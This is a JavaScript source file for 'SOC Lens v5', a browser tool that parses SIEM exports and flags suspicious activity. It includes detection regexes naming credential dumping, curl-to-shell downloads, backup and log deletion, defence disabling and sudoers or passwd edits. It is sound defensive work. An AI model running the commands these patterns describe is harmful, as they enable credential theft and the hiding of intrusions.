'use strict';
/* =========================================================
   SOC Lens v5 · análisis local de exportaciones de SIEM
   ========================================================= */
const VERSION = '5.0';
const NS = 'soclens.v5.';
const $  = (id) => document.getElementById(id);
const $$ = (sel, root = document) => Array.from((root || document).querySelectorAll(sel));

/* ---------- utilidades básicas ---------- */
const arrMin = (a) => { let m = Infinity; for (const v of a) { const x = +v; if (x < m) m = x; } return m; };
const arrMax = (a) => { let m = -Infinity; for (const v of a) { const x = +v; if (x > m) m = x; } return m; };
const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const norm = (s) => String(s ?? '').toLowerCase().normalize('NFD').replace(/[\u0300-\u036f]/g, '').replace(/[^a-z0-9]/g, '');
const low  = (s) => String(s ?? '').toLowerCase();
const p2   = (n) => String(n).padStart(2, '0');
const uniq = (a) => [...new Set(a)];
const nf   = new Intl.NumberFormat('es-ES');
const fmtN = (n) => nf.format(Number(n) || 0);
const tick = (ms = 16) => new Promise((r) => setTimeout(r, ms));
const clamp = (n, a, b) => Math.min(b, Math.max(a, n));

const fmt = (d) => (d instanceof Date && !isNaN(d))
  ? `${d.getFullYear()}-${p2(d.getMonth() + 1)}-${p2(d.getDate())} ${p2(d.getHours())}:${p2(d.getMinutes())}:${p2(d.getSeconds())}`
  : '—';
const fmtDay = (d) => (d instanceof Date && !isNaN(d)) ? `${d.getFullYear()}-${p2(d.getMonth() + 1)}-${p2(d.getDate())}` : '—';
const stamp = () => fmt(new Date()).replace(/[: ]/g, '-');
const fmtBytes = (n) => n > 1048576 ? `${(n / 1048576).toFixed(1)} MB` : n > 1024 ? `${(n / 1024).toFixed(0)} KB` : `${n} B`;

function fnv(str) {
  let h = 0x811c9dc5;
  for (let i = 0; i < String(str).length; i++) { h ^= String(str).charCodeAt(i); h = Math.imul(h, 0x01000193); }
  return (h >>> 0).toString(36);
}
async function sha256(buf) {
  try {
    if (!(window.crypto && crypto.subtle)) return null;
    const d = await crypto.subtle.digest('SHA-256', buf);
    return [...new Uint8Array(d)].map((x) => x.toString(16).padStart(2, '0')).join('');
  } catch (_) { return null; }
}
function lsGet(key, fallback = null) {
  try { const s = localStorage.getItem(NS + key); return s == null ? fallback : JSON.parse(s); }
  catch (_) { return fallback; }
}
function lsSet(key, val) {
  try { localStorage.setItem(NS + key, JSON.stringify(val)); return true; }
  catch (_) { return false; }
}
function lsDel(key) { try { localStorage.removeItem(NS + key); } catch (_) {} }

function download(name, content, type = 'text/plain;charset=utf-8') {
  const blob = content instanceof Blob ? content : new Blob([content], { type });
  const a = document.createElement('a');
  const url = URL.createObjectURL(blob);
  a.href = url; a.download = name; a.style.display = 'none';
  document.body.appendChild(a); a.click(); a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 2500);
}
function csvCell(v) {
  let s = String(v ?? '');
  if (/^[=+\-@\t\r]/.test(s)) s = "'" + s;   // neutraliza fórmulas en Excel
  return '"' + s.replace(/"/g, '""') + '"';
}
const toCsv = (rows) => '\ufeff' + rows.map((r) => r.map(csvCell).join(',')).join('\r\n');
async function copyText(text) {
  try { await navigator.clipboard.writeText(text); toast('Copiado al portapapeles', 'ok'); return true; }
  catch (_) {
    try {
      const ta = document.createElement('textarea'); ta.value = text; ta.style.position = 'fixed'; ta.style.opacity = '0';
      document.body.appendChild(ta); ta.select(); document.execCommand('copy'); ta.remove();
      toast('Copiado al portapapeles', 'ok'); return true;
    } catch (e) { toast('No se pudo copiar', 'err'); return false; }
  }
}

/* ---------- fechas ---------- */
let DATE1904 = false;
function validYear(d) { return d instanceof Date && !isNaN(d) && d.getFullYear() >= 1970 && d.getFullYear() <= 2100; }
function numDate(n) {
  if (!isFinite(n)) return null;
  if (n >= 1e12) { const d = new Date(n); return validYear(d) ? d : null; }
  if (n >= 1e9 && n < 1e11) { const d = new Date(n * 1000); return validYear(d) ? d : null; }
  let serial = n + (DATE1904 ? 1462 : 0);
  if (serial >= 20000 && serial <= 80000) {
    const whole = Math.floor(serial);
    const base = new Date(Date.UTC(1899, 11, 30) + whole * 864e5);
    const ms = Math.round((serial - whole) * 864e5);
    return new Date(base.getUTCFullYear(), base.getUTCMonth(), base.getUTCDate(), 0, 0, 0, ms);
  }
  return null;
}
function compactDate(s) {
  const y = +s.slice(0, 4), mo = +s.slice(4, 6), day = +s.slice(6, 8);
  const h = s.length >= 14 ? +s.slice(8, 10) : 0;
  const mi = s.length >= 14 ? +s.slice(10, 12) : 0;
  const se = s.length >= 14 ? +s.slice(12, 14) : 0;
  if (mo < 1 || mo > 12 || day < 1 || day > 31 || h > 23 || mi > 59 || se > 59) return null;
  const d = new Date(y, mo - 1, day, h, mi, se);
  return (d.getFullYear() === y && d.getMonth() === mo - 1 && d.getDate() === day) ? d : null;
}
function roundDate(d) {
  if (!(d instanceof Date) || isNaN(d)) return null;
  const ms = d.getMilliseconds();
  if (ms >= 990 || ms <= 10) {
    const x = new Date(d);
    x.setMilliseconds(0);
    if (ms >= 990) x.setSeconds(x.getSeconds() + 1);
    return x;
  }
  return d;
}
function parseDate(v) {
  if (v instanceof Date) return isNaN(v) ? null : roundDate(new Date(v));
  if (typeof v === 'number' && isFinite(v)) {
    const ns = String(Math.trunc(v));
    if (/^\d{8}$/.test(ns) || /^\d{14}$/.test(ns)) return compactDate(ns);
    return numDate(v);
  }
  let s = String(v ?? '').trim();
  if (!s || /^(n\/?a|null|none|undefined|—|-)$/i.test(s)) return null;
  if (/^\d{10,13}$/.test(s)) {
    const n = +s;
    if (s.length === 13) { const d = new Date(n); if (validYear(d)) return d; }
    else { const d = new Date(n * 1000); if (validYear(d)) return d; }
  }
  if (/^\d{8}$/.test(s) || /^\d{14}$/.test(s)) return compactDate(s);
  let m = s.match(/^(\d{4})[-/.](\d{1,2})[-/.](\d{1,2})(?:[ T](\d{1,2}):(\d{2})(?::(\d{2})(?:[.,](\d{1,3}))?)?)?\s*(Z|[+-]\d{2}:?\d{2})?$/);
  if (m) {
    if (m[8]) {
      const iso = s.replace(' ', 'T').replace(/([+-]\d{2})(\d{2})$/, '$1:$2');
      const d = new Date(iso);
      if (!isNaN(d)) return d;
    }
    const y = +m[1], mo = +m[2], day = +m[3], h = +(m[4] || 0), mi = +(m[5] || 0), se = +(m[6] || 0);
    const ms = m[7] ? +((m[7] + '00').slice(0, 3)) : 0;
    if (mo < 1 || mo > 12 || day < 1 || day > 31 || h > 23 || mi > 59 || se > 59) return null;
    const d = new Date(y, mo - 1, day, h, mi, se, ms);
    return (d.getFullYear() === y && d.getMonth() === mo - 1 && d.getDate() === day) ? d : null;
  }
  m = s.match(/^(\d{1,2})[\/.\-](\d{1,2})[\/.\-](\d{2,4})(?:[ ,T]+(\d{1,2}):(\d{2})(?::(\d{2}))?)?\s*(a\.?m\.?|p\.?m\.?)?$/i);
  if (m) {
    let a = +m[1], b = +m[2], y = +m[3];
    if (y < 100) y += y < 70 ? 2000 : 1900;
    let day, mo;
    if (a > 12) { day = a; mo = b; }
    else if (b > 12) { mo = a; day = b; }
    else { day = a; mo = b; } // preferencia es-ES: día/mes
    let h = +(m[4] || 0), mi = +(m[5] || 0), se = +(m[6] || 0);
    const ap = (m[7] || '').toLowerCase().replace(/\./g, '');
    if (ap === 'pm' && h < 12) h += 12;
    if (ap === 'am' && h === 12) h = 0;
    if (mo < 1 || mo > 12 || day < 1 || day > 31 || h > 23 || mi > 59 || se > 59) return null;
    const d = new Date(y, mo - 1, day, h, mi, se);
    return (d.getFullYear() === y && d.getMonth() === mo - 1 && d.getDate() === day) ? d : null;
  }
  const d = new Date(s);
  return validYear(d) ? d : null;
}

/* ---------- toasts, carga y modal ---------- */
function toast(msg, type = 'info', ms = 4200) {
  const box = $('toasts'); if (!box) return;
  const el = document.createElement('div');
  el.className = 'toast ' + (type === 'ok' || type === 'warn' || type === 'err' ? type : '');
  el.setAttribute('role', type === 'err' ? 'alert' : 'status');
  const ic = type === 'ok' ? '✓' : type === 'warn' ? '!' : type === 'err' ? '×' : 'i';
  el.innerHTML = `<span class="t-ic" aria-hidden="true">${ic}</span><span>${esc(tr(msg))}</span>`;
  box.appendChild(el);
  setTimeout(() => { el.classList.add('out'); setTimeout(() => el.remove(), 240); }, ms);
}
function showLoading(title = 'Analizando…', sub = '') {
  $('loadingTitle').textContent = title;
  $('loadingSub').textContent = sub;
  $('loading').hidden = false;
}
function setLoading(title, sub) {
  if (title) $('loadingTitle').textContent = title;
  if (sub != null) $('loadingSub').textContent = sub;
}
function hideLoading() { $('loading').hidden = true; }

let lastFocus = null;
function openModal(title, html) {
  lastFocus = document.activeElement;
  $('mTitle').textContent = title;
  $('mbody').innerHTML = html;
  $('modal').hidden = false;
  document.body.classList.add('modal-open');
  const box = $('modal').querySelector('.box');
  if (box) box.scrollTop = 0;
  setTimeout(() => {
    const target = box || $('mclose');
    try { target.focus({ preventScroll: true }); } catch (_) { target.focus(); }
  }, 30);
}
function closeModal() {
  $('modal').hidden = true;
  document.body.classList.remove('modal-open');
  if (lastFocus && document.contains(lastFocus)) { try { lastFocus.focus(); } catch (_) {} }
}

/* ---------- configuración y catálogos ---------- */
const DEFAULT_CFG = Object.freeze({
  perfilMinHoras: 3, perfilMinInicios: 3, perfilMinHorasHorario: 12, plazoCritico: 4, plazoAlto: 24, plazoMedio: 168, plazoBajo: 720,
  ventanaFuerzaBruta: 10, umbralFallos: 5, umbralFallosAlto: 20,
  horaInicio: 7, horaFin: 20, umbralCuentasIP: 3,
  umbralHosts: 3, umbralHostsAlto: 5, factorAnomalia: 2, minEventosAnomalia: 10,
  minEventosIP: 30, factorIP: 3, ventanaCorrelacion: 120, maxEvidencias: 300
});
const CFG_META = [
  { key: 'ventanaFuerzaBruta', label: 'Ventana de fuerza bruta (min)', min: 1, max: 120, group: 'Detección', help: 'Ventana para contar fallos consecutivos.' },
  { key: 'umbralFallos', label: 'Fallos para alerta', min: 2, max: 100, group: 'Detección', help: 'Mínimo de fallos en la ventana.' },
  { key: 'umbralFallosAlto', label: 'Fallos para criticidad Alta', min: 3, max: 500, group: 'Detección', help: 'Pico de fallos que eleva a Alto.' },
  { key: 'horaInicio', label: 'Inicio horario laboral', min: 0, max: 23, group: 'Horario', help: 'Hora local (0–23).' },
  { key: 'horaFin', label: 'Fin horario laboral', min: 1, max: 24, group: 'Horario', help: 'Hora local de cierre (1–24).' },
  { key: 'umbralCuentasIP', label: 'Cuentas por IP', min: 2, max: 50, group: 'Detección', help: 'IP con varias cuentas autenticadas.' },
  { key: 'umbralHosts', label: 'Equipos para movimiento lateral', min: 2, max: 30, group: 'Detección', help: 'Equipos distintos por usuario en 1 hora.' },
  { key: 'umbralHostsAlto', label: 'Equipos para criticidad Alta', min: 3, max: 60, group: 'Detección', help: 'Umbral de movimiento lateral Alto.' },
  { key: 'factorAnomalia', label: 'Factor de anomalía', min: 1.2, max: 10, group: 'Detección', help: 'Veces por encima del promedio.' },
  { key: 'minEventosAnomalia', label: 'Mínimo de eventos (anomalía)', min: 3, max: 500, group: 'Detección', help: 'Piso para considerar un pico.' },
  { key: 'minEventosIP', label: 'Eventos mínimos por IP', min: 10, max: 5000, group: 'Detección', help: 'Piso para actividad repetida de una IP.' },
  { key: 'factorIP', label: 'Factor de IP repetida', min: 1.2, max: 20, group: 'Detección', help: 'Veces por encima del promedio entre IP.' },
  { key: 'ventanaCorrelacion', label: 'Ventana de correlación (min)', min: 5, max: 1440, group: 'Correlación', help: 'Máximo de separación para unir hallazgos.' },
  { key: 'maxEvidencias', label: 'Máximo de evidencias por hallazgo', min: 50, max: 2000, group: 'Rendimiento', help: 'Se muestran y guardan como muestra; el conteo total se conserva.' },
  { key: 'perfilMinHoras', label: 'Horas de historial para la línea base', min: 1, max: 500, group: 'Línea base', help: 'Horas distintas con inicios de sesión antes de comparar una cuenta.' },
  { key: 'perfilMinInicios', label: 'Inicios de sesión mínimos en el historial', min: 1, max: 1000, group: 'Línea base', help: 'Inicios de sesión que debe tener el historial para comparar.' },
  { key: 'perfilMinHorasHorario', label: 'Historial para alertar por hora inusual', min: 1, max: 500, group: 'Línea base', help: 'Horas de historial necesarias para marcar una hora nunca usada.' },
  { key: 'plazoCritico', label: 'Plazo para Crítico (horas)', min: 1, max: 8760, group: 'Triage', help: 'Tiempo máximo abierto antes de marcar vencido.' },
  { key: 'plazoAlto', label: 'Plazo para Alto (horas)', min: 1, max: 8760, group: 'Triage', help: 'Tiempo máximo abierto antes de marcar vencido.' },
  { key: 'plazoMedio', label: 'Plazo para Medio (horas)', min: 1, max: 8760, group: 'Triage', help: 'Tiempo máximo abierto antes de marcar vencido.' },
  { key: 'plazoBajo', label: 'Plazo para Bajo (horas)', min: 1, max: 8760, group: 'Triage', help: 'Tiempo máximo abierto antes de marcar vencido.' }
];
const CFG_GROUPS = ['Detección', 'Horario', 'Correlación', 'Rendimiento', 'Línea base', 'Triage'];
function sanitizeCfg(src) {
  const out = { ...DEFAULT_CFG };
  CFG_META.forEach((m) => {
    const n = Number(src?.[m.key]);
    if (Number.isFinite(n)) out[m.key] = clamp(m.key === 'factorAnomalia' || m.key === 'factorIP' ? Math.round(n * 10) / 10 : Math.round(n), m.min, m.max);
  });
  if (out.horaFin <= out.horaInicio) out.horaFin = Math.min(24, out.horaInicio + 1);
  return out;
}
let CFG = sanitizeCfg(lsGet('config', DEFAULT_CFG));

const FIELDS = {
  ts:     { label: 'Fecha/hora del evento', kw: ['timestamp', 'time', 'fecha', 'date', 'hora', 'datetime', 'fechahora', 'eventtime', 'utctime', 'timecreated', 'systemtime'] },
  enc:    { label: 'Cifrado del ticket (Kerberos)', kw: ['ticketencryptiontype', 'ticketencryption', 'encryptiontype', 'etype', 'cifrado'] },
  file:   { label: 'Archivo (ruta o nombre)', kw: ['targetfilename', 'filename', 'filepath', 'objectname', 'archivo', 'ruta'] },
  reg:    { label: 'Clave de registro', kw: ['targetobject', 'registrykey', 'registrypath', 'clavederegistro'] },
  share:  { label: 'Recurso compartido', kw: ['sharename', 'recursocompartido'] },
  bytes:  { label: 'Bytes enviados', kw: ['bytesout', 'sentbytes', 'bytessent', 'outbytes', 'bytesenviados'] },
  user:   { label: 'Usuario', kw: ['user', 'username', 'usuario', 'account', 'cuenta', 'targetusername', 'subjectusername', 'accountname'] },
  ip:     { label: 'IP origen', kw: ['ip', 'srcip', 'sourceip', 'ipaddress', 'ipaddr', 'iporigen', 'origen', 'clientip', 'src', 'sourceaddress'] },
  host:   { label: 'Equipo de origen', kw: ['host', 'hostname', 'computer', 'equipo', 'workstation', 'device', 'dispositivo', 'maquina', 'activo', 'asset'] },
  port:   { label: 'Puerto de destino', kw: ['destinationport', 'destport', 'dstport', 'dport', 'destination_port', 'dest_port', 'targetport', 'puertodestino', 'puertodedestino'] },
  dest:   { label: 'Equipo de destino', kw: ['destination', 'destino', 'desthost', 'dsthost', 'dest', 'target', 'targethost', 'servidordestino', 'destinationip', 'destinationaddress'] },
  dept:   { label: 'Departamento', kw: ['departamento', 'department', 'depto', 'area', 'unidad', 'gerencia'] },
  eid:    { label: 'Event ID / Código', kw: ['eventid', 'idevento', 'evento', 'eventcode', 'codigo', 'code'] },
  action: { label: 'Acción / Descripción', kw: ['action', 'accion', 'description', 'descripcion', 'message', 'mensaje', 'activity', 'actividad', 'evento', 'detalle'] },
  status: { label: 'Resultado / Estado', kw: ['status', 'estado', 'resultado', 'result', 'outcome', 'disposition'] },
  proc:   { label: 'Proceso / Comando', kw: ['process', 'proceso', 'commandline', 'command', 'comando', 'image', 'cmd', 'processname'] },
  parent: { label: 'Proceso padre', kw: ['parentimage', 'parentcommandline', 'parentprocessname', 'parentprocess', 'procesopadre'] },
  logon:  { label: 'Tipo de logon', kw: ['logontype', 'logon', 'tipologon'] },
  tdet:   { label: 'Fecha de detección (opcional)', kw: ['detectiontime', 'deteccion', 'detection', 'detected', 'fechadeteccion', 'alerttime'] },
  tres:   { label: 'Fecha de respuesta/cierre (opcional)', kw: ['responsetime', 'respuesta', 'response', 'resolucion', 'resolved', 'cierre', 'closed', 'closedtime'] }
};
const ALL_KW = Object.values(FIELDS).flatMap((f) => f.kw);

const PATRONES = [
  { re: /mimikatz|sekurlsa|lsass|procdump.*lsass|comsvcs.*minidump/i, sev: 'Crítico', title: 'Posible volcado de credenciales', tactic: 'Credential Access', mitre: ['T1003.001'], accion: 'Aislar el equipo, preservar memoria y restablecer las credenciales expuestas.', why: 'Herramientas o rutas asociadas a la extracción de secretos de LSASS.' },
  { re: /vssadmin.*delete|wbadmin.*delete|bcdedit.*recoveryenabled|cipher\s+\/w|wmic.*shadowcopy.*delete/i, sev: 'Crítico', title: 'Eliminación de copias de respaldo o recuperación', tactic: 'Impact', mitre: ['T1490'], accion: 'Aislar el equipo de inmediato, verificar respaldos y buscar señales de cifrado masivo.', why: 'Patrón clásico de preparación de ransomware.' },
  { re: /wevtutil\s+(cl|clear-log)|clear-eventlog|remove-eventlog/i, sev: 'Crítico', title: 'Borrado de registros de eventos', tactic: 'Stealth', mitre: ['T1070.001'], accion: 'Preservar copias externas de los logs y revisar qué cuenta ejecutó el borrado.', why: 'La eliminación de logs busca ocultar la actividad del atacante.' },
  { re: /reg(\.exe)?\s+save\s+hklm\\(sam|security|system)|ntdsutil.*(ifm|ntds)|vssadmin.*ntds/i, sev: 'Crítico', title: 'Copia de bases de credenciales (SAM/NTDS)', tactic: 'Credential Access', mitre: ['T1003.002', 'T1003.003'], accion: 'Aislar el equipo, rotar credenciales de dominio y revisar el destino del archivo.', why: 'Copia de SAM, SECURITY o NTDS.dit para extraer hashes.' },
  { re: /-enc(odedcommand)?\b|frombase64string|-[eE][nN][cC]\s+[A-Za-z0-9+/=]{20,}/, sev: 'Alto', title: 'PowerShell con comando codificado', tactic: 'Execution', mitre: ['T1059.001', 'T1027'], accion: 'Decodificar el comando en Base64 y revisar qué ejecutó.', why: 'La codificación se usa para evadir inspección de línea de comandos.' },
  { re: /invoke-expression|\biex\b|downloadstring|downloadfile|invoke-webrequest|\biwr\b|net\.webclient/i, sev: 'Alto', title: 'Descarga o ejecución remota desde PowerShell', tactic: 'Execution', mitre: ['T1059.001', 'T1105'], accion: 'Revisar la URL descargada, el proceso padre y los archivos creados.', why: 'Descarga y ejecución de contenido remoto desde una shell.' },
  { re: /certutil.*-urlcache|bitsadmin.*\/transfer|mshta|regsvr32.*\/i:|rundll32.*javascript/i, sev: 'Alto', title: 'Binario del sistema usado para descargar o ejecutar', tactic: 'Stealth', mitre: ['T1218', 'T1105'], accion: 'Revisar el archivo descargado, su firma digital y el dominio de origen.', why: 'Living-off-the-land: binarios firmados usados para evadir controles.' },
  { re: /net(\.exe)?\s+user\s+\S+\s+.*\/add|net(\.exe)?\s+localgroup\s+administrators/i, sev: 'Alto', title: 'Creación de cuenta o adición a administradores', tactic: 'Persistence', mitre: ['T1136.001', 'T1098'], accion: 'Verificar si la cuenta o la membresía fue autorizada y revertir lo que no lo esté.', why: 'Alta persistencia mediante cuentas o privilegios nuevos.' },
  { re: /sc(\.exe)?\s+create|new-service|sc\.exe\s+config/i, sev: 'Alto', title: 'Instalación o modificación de servicio', tactic: 'Persistence', mitre: ['T1543.003'], accion: 'Revisar el binario del servicio, su firma y el proceso que lo creó.', why: 'Los servicios son un mecanismo frecuente de persistencia y ejecución.' },
  { re: /schtasks.*\/create|reg(\.exe)?\s+add.*\\run/i, sev: 'Medio', title: 'Posible persistencia (tarea programada o clave Run)', tactic: 'Persistence', mitre: ['T1053.005'], accion: 'Revisar la tarea o clave creada y el binario que ejecuta.', why: 'Persistencia automática al iniciar sesión o por programación.' },
  { re: /netsh.*advfirewall.*(off|disable)|set-mppreference.*disable|add-mppreference.*exclusion|disable-windowsoptionalfeature.*defender/i, sev: 'Alto', title: 'Desactivación de defensas del sistema', tactic: 'Stealth', mitre: ['T1562.001'], accion: 'Reactivar las protecciones, revisar exclusiones y buscar los binarios que las desactivaron.', why: 'El atacante intenta operar sin antivirus ni firewall.' },
  { re: /taskkill.*(msmpeng|windefend)|net\s+stop\s+(windefend|sense|mpssvc|sharedaccess)/i, sev: 'Alto', title: 'Intento de detener servicios de seguridad', tactic: 'Stealth', mitre: ['T1562.001'], accion: 'Revisar qué proceso intentó detener la protección y si tuvo éxito.', why: 'Detener EDR/Defender suele preceder a la ejecución maliciosa.' },
  { re: /psexec|wmic.*process.*call.*create|winrs|enter-pssession|invoke-command/i, sev: 'Medio', title: 'Ejecución remota de comandos', tactic: 'Lateral Movement', mitre: ['T1021.002', 'T1047'], accion: 'Validar si la ejecución remota era administración legítima y desde qué cuenta.', why: 'Movimiento lateral mediante ejecución remota.' },
  { re: /nltest|adfind|sharphound|bloodhound|net\s+group\s+.*\/domain/i, sev: 'Medio', title: 'Enumeración de dominio o directorio activo', tactic: 'Discovery', mitre: ['T1087.002', 'T1018'], accion: 'Revisar la cuenta, el equipo y si la enumeración precede a otros hallazgos.', why: 'Reconocimiento del dominio antes de escalar o moverse lateralmente.' },
  { re: /rclone|megasync|dropbox.*upload|onedrive.*upload/i, sev: 'Medio', title: 'Herramienta de sincronización o exfiltración', tactic: 'Exfiltration', mitre: ['T1567'], accion: 'Revisar qué datos se copiaron y el destino externo.', why: 'Herramientas de nube usadas para sacar información.' },
  { re: /whoami|systeminfo|ipconfig\s+\/all|net\s+(view|group)\b|tasklist|quser/i, sev: 'Bajo', title: 'Reconocimiento del sistema', tactic: 'Discovery', mitre: ['T1033', 'T1082'], accion: 'Correlacionar con otros eventos de la misma cuenta y equipo.', why: 'Comandos de reconocimiento local; por sí solos no confirman ataque.' },
  { re: /\b(7z|7za|rar|winrar|zip)(\.exe)?\s+(a|-a)\b|\bzip\s+-r\b|compress-archive\b|\btar\s+-?[czj]+f\b/i, sev: 'Medio', title: 'Archivado de datos antes de su salida', tactic: 'Collection', mitre: ['T1560.001'], accion: 'Revisar qué se archivó, quién lo hizo y si el archivo salió del equipo o se protegió con contraseña.', why: 'Comprimir datos en un único archivo es un paso habitual antes de sacarlos del entorno.' },
  { re: /\b(curl|wget)\b[^|\n]*\|\s*(ba|z|da)?sh\b/i, sev: 'Alto', title: 'Descarga que se ejecuta directamente en una shell', tactic: 'Execution', mitre: ['T1059.004', 'T1105'], accion: 'Revisar el contenido descargado y el origen; bloquear el dominio y revisar otros equipos que lo hayan contactado.', why: 'Ejecutar lo descargado sin revisarlo es un patrón común de instalación de software malicioso en Linux y macOS.' },
  { re: /base64\s+(-d|--decode)[^|\n]*\|\s*(ba|z|da)?sh\b|openssl\s+enc\s+-d[^|\n]*\|\s*(ba)?sh\b/i, sev: 'Alto', title: 'Comando codificado ejecutado en una shell', tactic: 'Execution', mitre: ['T1027', 'T1059.004'], accion: 'Decodificar el contenido sin ejecutarlo y revisar qué hace; revisar el proceso padre.', why: 'Ocultar comandos con base64 para ejecutarlos en una shell es una forma habitual de evadir revisiones.' },
  { re: /crontab\s+-[le]\b|\/etc\/cron\.(d|daily|hourly|weekly|monthly)\/|\/etc\/crontab|systemctl\s+(enable|daemon-reload)|\/etc\/systemd\/system\/\S+\.service|\.config\/autostart\//i, sev: 'Medio', title: 'Persistencia por cron o servicio systemd', tactic: 'Persistence', mitre: ['T1053.003', 'T1543.002'], accion: 'Revisar la tarea o servicio, quién lo creó y si está previsto por el equipo de administración.', why: 'Las tareas programadas y los servicios se ejecutan en cada arranque o intervalo y permiten mantener el acceso.' },
  { re: /\buseradd\b|\badduser\b|usermod\s+-aG\s+(sudo|wheel|admin)\b|dscl\s+\.\s+-create\s+\/Users|sysadminctl\s+-addUser/i, sev: 'Alto', title: 'Cuenta local creada o añadida a un grupo privilegiado', tactic: 'Persistence', mitre: ['T1136.001', 'T1098'], accion: 'Confirmar con el administrador que la cuenta es legítima; si no lo es, deshabilitarla y revisar su actividad.', why: 'Una cuenta nueva o con privilegios de administrador permite volver a entrar aunque se cambien las credenciales originales.' },
  { re: /launchctl\s+(load|bootstrap)\b|\/Library\/LaunchAgents\/|\/Library\/LaunchDaemons\//i, sev: 'Medio', title: 'Persistencia con launchd en macOS', tactic: 'Persistence', mitre: ['T1543.001', 'T1543.004'], accion: 'Revisar el archivo .plist, el programa al que apunta y si su instalación fue aprobada.', why: 'Los agentes y demonios de launchd se cargan al iniciar sesión o al arrancar el equipo.' },
  { re: /security\s+(dump-keychain|find-generic-password\s+-g|find-internet-password\s+-g)/i, sev: 'Alto', title: 'Acceso al llavero de macOS', tactic: 'Credential Access', mitre: ['T1555.001'], accion: 'Identificar el proceso y la cuenta; revisar si se extrajeron contraseñas y cambiarlas.', why: 'El llavero guarda contraseñas de aplicaciones y sitios web; volcarlo expone credenciales reutilizables.' },
  { re: /\bosascript\b/i, sev: 'Medio', title: 'Ejecución de AppleScript', tactic: 'Execution', mitre: ['T1059.002'], accion: 'Revisar el script y el proceso que lo lanzó; confirmar si es administración legítima.', why: 'AppleScript puede controlar aplicaciones y pedir credenciales; es un uso habitual en ataques contra macOS.' },
  { re: /chmod\s+\+x\s+(\/tmp|\/var\/tmp|\/dev\/shm)\/|(^|\s)(\/tmp|\/var\/tmp|\/dev\/shm)\/\S+(\s*&)?\s*$/i, sev: 'Alto', title: 'Ejecución desde un directorio temporal', tactic: 'Execution', mitre: ['T1059.004'], accion: 'Conservar el archivo para análisis, identificar quién lo creó y revisar el proceso que lo ejecuta.', why: 'Los directorios temporales son escribibles por cualquier usuario; los atacantes dejan allí sus herramientas.' },
  { re: /history\s+-c\b|unset\s+HISTFILE|HISTFILE=\/dev\/null|rm\s+-rf?\s+~?\/?\.(bash|zsh)_history/i, sev: 'Alto', title: 'Borrado del historial de comandos', tactic: 'Stealth', mitre: ['T1070.003'], accion: 'Revisar qué comandos se ejecutaron antes y quién lo hizo.', why: 'Borrar el historial de comandos oculta la actividad del atacante.' },
  { re: />\s*\/var\/log\/(auth\.log|secure|syslog|wtmp|btmp)/i, sev: 'Alto', title: 'Vaciado de registros del sistema (Linux/macOS)', tactic: 'Defense Impairment', mitre: ['T1685.006'], accion: 'Preservar los registros que queden y revisar qué se borró y cuándo.', why: 'Vaciar los registros del sistema oculta la actividad del atacante.' },
  { re: /authorized_keys|\bssh-(rsa|ed25519|ecdsa)\s+[A-Za-z0-9+\/=]{20,}/i, sev: 'Alto', title: 'Clave SSH añadida o modificada', tactic: 'Persistence', mitre: ['T1098.004'], accion: 'Confirmar con el dueño de la cuenta que la clave es suya; si no, retirarla y revisar los inicios de sesión por SSH de esa cuenta.', why: 'Una clave pública añadida a authorized_keys permite volver a entrar sin contraseña, aunque cambien la contraseña.' },
  { re: /(>>?|tee(\s+-a)?|sed\s+-i)\s*\S*\/etc\/sudoers|\bvisudo\b|\/etc\/sudoers\.d\//i, sev: 'Alto', title: 'Cambio en la configuración de sudo', tactic: 'Privilege Escalation', mitre: ['T1548.003'], accion: 'Revisar la línea añadida en sudoers y quién la escribió; restaurar el archivo desde una copia conocida.', why: 'Modificar sudoers concede privilegios de administrador a una cuenta sin pasar por el proceso de cuentas.' },
  { re: /\b(insmod|modprobe)\s+\S+|\bkextload\b/i, sev: 'Alto', title: 'Carga de módulo de kernel', tactic: 'Persistence', mitre: ['T1547.006'], accion: 'Identificar el módulo, su origen y si está aprobado; un módulo no firmado puede ocultar procesos y archivos.', why: 'Los módulos del kernel se ejecutan con el máximo privilegio y pueden ocultar la actividad del atacante.' },
  { re: /xattr\s+(-\S+\s+)*-d\s+com\.apple\.quarantine|\bxattr\s+-cr?\b/i, sev: 'Alto', title: 'Eliminación de la marca de cuarentena de macOS', tactic: 'Defense Impairment', mitre: ['T1553.001'], accion: 'Revisar qué archivo se liberó de Gatekeeper, de dónde vino y si el programa se ejecutó después.', why: 'Quitar la marca de cuarentena evita que Gatekeeper revise un archivo descargado de internet.' },
  { re: /\bTCC\.db\b|\btccutil\s+reset\b/i, sev: 'Alto', title: 'Modificación de los permisos de privacidad de macOS (TCC)', tactic: 'Privilege Escalation', mitre: ['T1548.006'], accion: 'Revisar qué aplicación recibió acceso a cámara, micrófono, disco o accesibilidad y si fue aprobado.', why: 'La base TCC decide qué aplicaciones pueden leer datos personales; modificarla da acceso sin que el usuario lo vea.' },
  { re: /(>>?|tee(\s+-a)?)\s*\/etc\/(passwd|shadow|group)\b|\bsed\s+-i\b[^\n]*\/etc\/(passwd|shadow)\b/i, sev: 'Alto', title: 'Escritura directa en /etc/passwd, /etc/shadow o /etc/group', tactic: 'Persistence', mitre: ['T1098'], accion: 'Revisar la línea añadida o cambiada, quién lo hizo y comparar el archivo con una copia conocida.', why: 'Editar los archivos de cuentas a mano evita la herramienta de administración y permite crear o cambiar cuentas sin dejar el registro habitual.' },
];
const PLAN = {
  'Kerberoasting': { imp: 'Robo de credenciales de cuentas de servicio y acceso con sus permisos.', i: 'identificar la cuenta solicitante y los servicios pedidos.', c: 'cambiar la contraseña de las cuentas de servicio afectadas.', r: 'migrar las cuentas de servicio a AES y usar contraseñas largas.' },
  'Cifrado masivo de archivos': { imp: 'Cifrado de datos, pérdida de disponibilidad y posible extorsión.', i: 'identificar el proceso que creó los archivos y el primer archivo cifrado.', c: 'aislar el equipo y bloquear la cuenta usada.', r: 'restaurar desde respaldos verificados y revisar cómo entró el atacante.' },
  'Persistencia por clave Run': { imp: 'Persistencia que se ejecuta en cada inicio de sesión.', i: 'revisar el programa al que apunta la clave y si su instalación fue aprobada.', c: 'eliminar la entrada si no está justificada.', r: 'revisar si otros equipos tienen la misma entrada.' },
